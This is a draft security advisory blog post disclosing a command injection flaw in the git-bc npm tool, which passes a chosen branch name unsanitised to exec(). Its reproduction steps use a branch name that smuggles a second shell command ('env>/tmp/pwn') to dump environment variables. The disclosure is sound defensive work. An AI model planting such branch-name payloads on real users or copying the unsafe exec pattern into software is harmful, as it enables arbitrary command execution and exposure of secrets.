---
title: "Command Injection in `git-bc`"
description: >-
  A command injection vulnerability was found in the `git-bc` tool, a command-line tool that allows users to checkout a git branch while it prompts for the branch name on the command-line. This post details the vulnerability and how it can be exploited.
pubDate: '2025-12-12'
categories: ['']
keywords: []
slug: 'disclosing-a-command-injection-vulnerability-in-git-checkout-tool'
draft: true
tags: ['nodejs', 'git', 'command injection', 'cve']
image: ~/assets/images/blog/nodejs-vulnerability-scanner-eol.jpeg
---

`git-bc` is an interactive command-line tool that allows users to checkout a git branch while it prompts for the branch name on the command-line. It is available as an npm package and can be installed via `npm install -g git-bc`.

Resources: 
 * Project's npm package: https://github.com/ruyadorno/git-bc
 * Project's npm package: https://www.npmjs.com/package/git-bc
 
## Command Injection Vulnerability

The `git-bc` tool is vulnerable to a command injection vulnerability because it passes the branch name to the `git checkout` command using the Node.js child process module's `exec()` function without proper input validation or sanitization. This could result in arbitrary command execution if a malicious branch name is provided that uses shell metacharacters to inject additional commands.

The following vulnerable code snippets demonstrates the issue from the library's code-base:

```js
  function onBranchChosen(answers) {
    exec(
      'git checkout ' + stripAnsi(answers.branches),
      onCheckout.bind(null, answers.branches)
    );
  }
```

## Reproduction Steps to Exploit

1. Create a new branch with a malicious branch name that includes a command injection payload.
   
```bash
git branch "hithere;env>/tmp/pwn"
```

2. Confirm the branch names to show it listed:

```bash
$ git branch -a
  hithere;env>/tmp/pwn
* master
  remotes/origin/HEAD -> origin/master
  remotes/origin/master
```

3. Run the `git-bc` tool and select the malicious branch name:

```bash

$ git bc
? Select a branch to checkout:   hithere;env>/tmp/pwn
✔  Switched to branch 'hithere;env>/tmp/pwn'
```

4. Confirm the command injection payload was executed:

```bash
$ ls -alh /tmp/pwn 
-rw-r--rw- 1 guest guest 6.4K Dec 27 18:22 /tmp/pwn
```

## Impact

While the real-world implications of this are somewhat limited and miniscule due to the reason that the user is already consciously running a very sensitive CLI command, there is still room for user error that might lead to a malicious branch name being checked out, and hence the command injection payload being executed.

For example, consider that the attacker can generate their own branch names in remote repositories, ask a maintainer who uses `git-bc` to checkout their branch, and potentially encode the branch name using special characters (trojan source text, base64) or just obscure it using a very long name to make it less obvious.

If a fix can be applied to this issue, it would be a good practice to do so and ensure secure-by-design conventions that do not expose the user to such risks, even if they are minimal.

## References

This very much resembles the [pullit](https://security.snyk.io/vuln/npm:pullit:20180214) vulnerability which also relied on an interactive way to checkout a branch and was vulnerable to command injection because it was possible to hide the malicious payload in the branch name.

## Vulnerable versions

All versions of git-bc are vulnerable to this issue, up to and including to the latest version of `1.2.2`.

# Author

Liran Tal